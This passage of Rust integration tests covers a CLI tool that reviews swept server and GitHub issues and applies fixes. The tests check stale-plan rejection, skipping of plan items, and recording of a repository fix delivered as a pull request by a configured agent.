    assert!(sandbox.sweep("server-issues").status.success());
    let runs = sandbox.runs();
    let out = apply(&sandbox, "fix-all-first", &["--yes"], "");
    assert!(!out.status.success());
    let stderr = text(&out.stderr);
    assert!(
        stderr.contains("the plan is out of date: server:web was swept again since the review"),
        "{stderr}"
    );
    assert_eq!(sandbox.runs(), runs);
    assert_eq!(dismissals(&sandbox), serde_json::Value::Null);
}

#[test]
fn apply_leaves_out_skipped_items() {
    let sandbox = Sandbox::new(WEB);
    assert!(sandbox.sweep("server-issues").status.success());
    let keys = web_keys(&sandbox);
    assert!(sandbox.cli("review", &["review"]).status.success());
    let runs = sandbox.runs();

    let unknown = apply(&sandbox, "ok", &["--skip", "0123456789abcdef", "--yes"], "");
    assert!(!unknown.status.success());
    assert!(text(&unknown.stderr).contains("0123456789abcdef is not an item of the plan"));

    let both = apply(
        &sandbox,
        "ok",
        &["--skip", &keys[0], "--skip", &keys[1], "--yes"],
        "",
    );
    assert!(!both.status.success());
    assert!(text(&both.stderr).contains("the plan has nothing to fix or dismiss"));

    let out = apply(&sandbox, "ok", &["--skip", &keys[0]], "y\n");
    let stdout = text(&out.stdout);
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert!(
        stdout.contains(&format!(
            "Not touched (1):\n  server/listening.txt on server:web [{}]: left out\n",
            keys[0]
        )),
        "{stdout}"
    );
    assert!(!stdout.contains("in one run"), "{stdout}");
    assert_eq!(sandbox.runs(), runs, "no fix ran");
    assert!(dismissals(&sandbox)[&keys[1]].is_object());
    assert!(!sandbox.path().join("data/state/fixes.jsonl").exists());
}

#[test]
fn apply_fixes_a_repository_item_as_its_own_pull_request() {
    let sandbox = Sandbox::new("agent = \"claude\"\n\n[github]\nrepos = [\"o/r\"]\n");
    assert!(sandbox.sweep("issue").status.success());
    let key = sandbox.issue_key("github-o--r");
    assert!(
        sandbox
            .cli("review-fix-every", &["review"])
            .status
            .success()
    );

    let out = apply(&sandbox, "fix", &["--yes"], "");
    let stdout = text(&out.stdout);
    assert!(out.status.success(), "{}", text(&out.stderr));
    assert!(
        stdout.contains(&format!(
            "\nFix {key} on the GitHub repository o/r, as a pull request, with claude: s\n"
        )),
        "{stdout}"
    );
    assert!(
        stdout.contains("github:o/r: fixed: pinned the action (https://github.com/o/r/pull/7)"),
        "{stdout}"
    );
    let [record] = &sandbox.fixes()[..] else {
        panic!("one fix recorded")
    };
    assert_eq!(record["key"], key.as_str());
    assert_eq!(record["pull_request"], "https://github.com/o/r/pull/7");
}
